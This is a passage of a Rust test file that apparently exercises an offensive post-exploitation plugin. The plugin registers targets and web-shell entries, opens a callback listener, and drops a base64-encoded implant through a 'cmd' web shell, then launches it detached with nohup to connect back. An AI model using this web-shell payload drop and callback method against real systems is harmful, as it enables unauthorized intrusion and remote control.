        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("JSON 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };
    copy_seed(&env, "bash");

    let (base_url, srv) = spawn_cs_scripted_exec_endpoint(true, 4);
    let (base_url2, srv2) = spawn_cs_scripted_exec_endpoint(false, 1);
    let v = ok(
        &st,
        r#"{"action":"target_add","name":"host-a","host":"10.0.0.7"}"#,
    );
    let tid = v["target"]["target_id"].as_str().unwrap().to_string();
    let exec_decl = serde_json::json!({
        "param": "cmd", "place": "query", "encode": "raw",
        "out_prefix": "OUT:", "out_suffix": ":END"
    })
    .to_string();
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_add","target_id":"{tid}","kind":"entry","title":"sh","url":"{base_url}exec.php","exec":{exec_decl}}}"#
        ),
    );
    let eid = v["entry"]["entry_id"].as_str().unwrap().to_string();
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_add","target_id":"{tid}","kind":"entry","title":"sh-no-precheck","url":"{base_url2}exec.php","exec":{exec_decl}}}"#
        ),
    );
    let eid2 = v["entry"]["entry_id"].as_str().unwrap().to_string();

    let port = free_cs_port();
    let v = ok(
        &st,
        &format!(r#"{{"action":"cs_listen","enabled":true,"port":{port}}}"#),
    );
    let listen_port = v["actual_port"].as_u64().unwrap() as u16;
    let token = v["token"].as_str().unwrap().to_string();

    // ---- happy path：四步全过（预检/写入/探活/拉起）----
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"cs_launch","lang":"bash","entry_id":"{eid}","path":"/tmp/gc_probe.sh","callback_host":"127.0.0.1","callback_port":{listen_port}}}"#
        ),
    );
    assert_eq!(v["mode"], "exec-drop", "{}", v);
    assert_eq!(v["interp_ok"], true, "{}", v);
    assert_eq!(v["probe_ok"], true, "{}", v);
    assert_eq!(v["path"], "/tmp/gc_probe.sh");
    assert_eq!(v["shell"], "sh", "缺省壳");
    let raws = srv.join().unwrap();
    assert_eq!(raws.len(), 4, "预检/写入/探活/拉起四请求");
    let cmd_of = |i: usize| -> String {
        let q = raws[i]
            .lines()
            .next()
            .unwrap_or("")
            .split(' ')
            .nth(1)
            .unwrap_or("")
            .to_string();
        percent_decode(
            q.split('?')
                .nth(1)
                .unwrap_or("")
                .split('&')
                .find_map(|kv| kv.strip_prefix("cmd="))
                .unwrap_or(""),
        )
    };
    assert!(cmd_of(0).contains("command -v bash"), "{}", cmd_of(0));
    assert!(
        cmd_of(1).contains("|base64 -d>") && cmd_of(1).contains("/tmp/gc_probe.sh"),
        "写入形态: {}",
        cmd_of(1)
    );
    assert!(cmd_of(2).contains("|base64"), "探活形态: {}", cmd_of(2));
    assert!(
        cmd_of(3).starts_with("nohup bash '/tmp/gc_probe.sh' >/dev/null 2>&1 </dev/null &"),
        "拉起脱管形态: {}",
        cmd_of(3)
    );
    // 写入的 b64 解码回 = 渲染后的执行件（GC1/token/回连地址三件套在场——
    // 投放的不是模板是渲染产物）。
    let b64_of = |cmd: &str| -> String {
        cmd.split("printf %s '")
            .nth(1)
            .and_then(|r| r.split('\'').next())
            .unwrap_or("")
            .to_string()
    };
    let w = b64_of(&cmd_of(1));
    assert!(!w.is_empty(), "写入携带 b64: {}", cmd_of(1));
    use base64::Engine as _;
    let decoded = String::from_utf8(
        base64::engine::general_purpose::STANDARD
            .decode(&w)
            .expect("写入 b64 可解"),
    )
    .unwrap();
    assert!(
        decoded.contains("GC1 ") && decoded.contains(&token),
        "{decoded}"
    );
    assert!(decoded.contains("127.0.0.1"), "回连地址已渲染: {decoded}");
    assert!(!decoded.contains("{{"), "无残留占位符");

    // ---- 预检失败：单请求即停（不写盘不拉起——精确诊断）----
    let e = err(
        &st,
        &format!(
            r#"{{"action":"cs_launch","lang":"bash","entry_id":"{eid2}","path":"/tmp/gc_probe.sh","callback_host":"127.0.0.1","callback_port":{listen_port}}}"#
        ),
    );
    assert!(e.contains("解释器") && e.contains("换语言包"), "got: {e}");
    let raws2 = srv2.join().unwrap();
    assert_eq!(raws2.len(), 1, "预检失败即停");

    // ---- 形态不支持：path 引号拒 + cmd 壳下无 bash ----
    let e = err(
        &st,
        &format!(
            r#"{{"action":"cs_launch","lang":"bash","entry_id":"{eid}","path":"/tmp/g'c.sh","callback_host":"127.0.0.1","callback_port":{listen_port}}}"#
        ),
    );
    assert!(e.contains("path 不能含引号"), "got: {e}");
    let e = err(
        &st,
        &format!(
            r#"{{"action":"cs_launch","lang":"bash","entry_id":"{eid}","path":"/tmp/gc.sh","shell":"cmd","callback_host":"127.0.0.1","callback_port":{listen_port}}}"#
        ),
    );
    assert!(e.contains("cmd 壳下无 bash"), "got: {e}");
}
